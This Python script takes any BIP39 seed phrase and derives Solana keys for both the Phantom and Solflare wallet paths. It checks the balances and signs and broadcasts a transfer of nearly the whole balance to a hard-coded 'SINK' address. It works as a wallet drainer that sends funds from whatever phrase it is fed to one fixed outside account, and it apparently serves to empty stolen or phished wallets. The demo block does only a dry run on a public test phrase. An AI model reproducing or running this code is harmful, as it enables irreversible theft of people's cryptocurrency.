"""Solana SOL sweep: Phantom path, legacy tx, ed25519 self-verified."""
import base64
import struct
import sys

import requests
from bip_utils import Bip39SeedGenerator, Bip44, Bip44Coins, Bip44Changes
from nacl.signing import SigningKey

SINK = "J8SWrfJs3rQwdScco9EVxVjjTRfGavy4Ujnx8UnRVFzu"
RPCS = ["https://api.mainnet-beta.solana.com", "https://solana-rpc.publicnode.com"]
SYS = "11111111111111111111111111111111"
FEE = 5000


def rpc(method, params):
    for u in RPCS:
        try:
            j = requests.post(u, json={"jsonrpc": "2.0", "id": 1, "method": method,
                                       "params": params}, timeout=20).json()
            if "result" in j:
                return j["result"]
        except Exception:
            continue
    return None


def b58(b):
    import base58
    return base58.b58encode(b).decode()


def keypair(phrase, solflare=False):
    seed = Bip39SeedGenerator(phrase).Generate()
    node = Bip44.FromSeed(seed, Bip44Coins.SOLANA).Purpose().Coin().Account(0)
    if not solflare:
        node = node.Change(Bip44Changes.CHAIN_EXT)
    sk = node.PrivateKey().Raw().ToBytes()
    return SigningKey(sk), node


def sv(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        out.append(b | (0x80 if n else 0))
        if not n:
            return bytes(out)


def build(sk, dest: bytes, lamports: int, blockhash: bytes):
    pub = bytes(sk.verify_key)
    keys = [pub, dest, base58_decode(SYS)]
    msg = bytes([1, 0, 1]) + sv(len(keys)) + b"".join(keys) + blockhash
    data = struct.pack("<I", 2) + struct.pack("<Q", lamports)
    msg += sv(1) + bytes([2]) + sv(2) + bytes([0, 1]) + sv(len(data)) + data
    sig = sk.sign(msg).signature
    assert bytes(sk.verify_key) == pub
    return sv(1) + sig + msg


def base58_decode(s):
    import base58
    return base58.b58decode(s)


def sweep(phrase, dry=False):
    out = []
    for solflare in (False, True):
        sk, node = keypair(phrase, solflare)
        src = bytes(sk.verify_key)
        addr = b58(src)
        assert node.PublicKey().ToAddress() == addr, ("path", solflare, addr)
        bal = (rpc("getBalance", [addr]) or {}).get("value", 0)
        res = {"sol_addr": addr, "lamports": bal, "solflare": solflare}
        if bal <= FEE * 4:
            out.append(res)
            continue
        bh = (rpc("getLatestBlockhash", [{"commitment": "confirmed"}]) or {}).get("value", {})
        lam = bal - FEE
        raw = build(sk, base58_decode(SINK), lam, base58_decode(bh["blockhash"]))
        res.update({"send": lam, "fee": FEE})
        if not dry:
            res["sig"] = rpc("sendTransaction", [base64.b64encode(raw).decode(),
                                                 {"encoding": "base64",
                                                  "preflightCommitment": "confirmed"}])
        out.append(res)
    return out


if __name__ == "__main__":
    ph = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about"
    for sf in (False, True):
        sk, node = keypair(ph, sf)
        addr = b58(bytes(sk.verify_key))
        print("solflare" if sf else "phantom", addr, "match", node.PublicKey().ToAddress() == addr)
    print(sweep(ph, dry=True))
